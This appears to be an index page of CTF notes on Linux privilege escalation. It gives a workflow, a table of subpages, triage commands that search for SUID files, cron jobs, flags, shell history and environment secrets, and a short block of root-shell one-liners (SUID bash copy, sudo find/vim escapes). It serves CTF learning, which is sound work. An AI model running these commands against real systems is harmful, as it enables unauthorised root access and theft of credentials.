# Linux

Linux CTF work usually follows one path: get a shell, stabilize it, enumerate local misconfigurations, escalate to root, then read the flag or reach the next host.

## Start

1. Get a shell and check `id`, `hostname`, `pwd`, and `sudo -l`.
2. Stabilize the shell if it has no TTY; broken prompts and missing job control slow everything down.
3. Enumerate users, groups, SUID/SGID files, capabilities, cron/timers, writable files, secrets, and localhost services.
4. Prefer misconfigurations (sudo, SUID, capabilities, cron, writable root files) over kernel exploits.
5. Read the challenge source/config when available; it often shows the intended privesc path.
6. Record every finding before trying exploits, especially if the box may reset.

## Pick The Page

| Symptom | Page |
| --- | --- |
| Raw reverse shell, no TTY, broken Ctrl-C/arrows | [Shell Stabilization](shell-stabilization.md) |
| Just landed on the box, need a checklist | [Enumeration](enumeration.md) |
| `sudo -l`, writable files, credentials, kernel version | [Privilege Escalation](privesc.md) |
| SUID/SGID binaries, GTFOBins, custom binary | [SUID / SGID](suid-sgid.md) |
| Cron jobs, systemd timers, wildcard injection | [Cron](cron.md) |
| `getcap` output, `cap_setuid`, `cap_dac_*` | [Capabilities](capabilities.md) |
| Docker socket, privileged container, Kubernetes token | [Container Escape](container-escape.md) |
| Command injection sink, filter bypass, shell one-liners | [Command Injection](command-injection.md) |
| Reverse shells, file transfer, grep/find one-liners | [Useful Commands](useful-commands.md) |

## Quick Triage

```bash
id
hostname
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
crontab -l 2>/dev/null
cat /etc/crontab /etc/cron.d/* 2>/dev/null
ps auxww
ss -tulpn 2>/dev/null
```

Look for flags and readable secrets early:

```bash
cat /flag /flag.txt /root/flag* /home/*/flag* 2>/dev/null
find / -maxdepth 3 -iname '*flag*' 2>/dev/null
env
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
```

## Try

```bash
# SUID copy
cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; /tmp/rootbash -p

# Sudo GTFOBins examples
sudo find . -exec /bin/sh \; -quit
sudo vim -c ':!/bin/sh'

# PTY upgrade
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Watch root jobs without root
./pspy64 -pf -i 1000
```

## Target Checklist

```text
users/groups/sudo
SUID, SGID, capabilities
cron, systemd timers, anacron, logrotate
writable root scripts/configs and PATH
readable secrets, history, SSH keys, backups
localhost-only services and internal ports
container markers, runtime sockets, Kubernetes tokens
kernel/sudo/polkit versions
```

## References

- [GTFOBins](https://gtfobins.github.io/)
- [HackTricks: Linux Privilege Escalation](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html)
- [PayloadsAllTheThings: Linux Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Linux%20Privilege%20Escalation)
- [PEASS-ng / LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [pspy](https://github.com/DominicBreuker/pspy)
- [RevShells](https://www.revshells.com/)
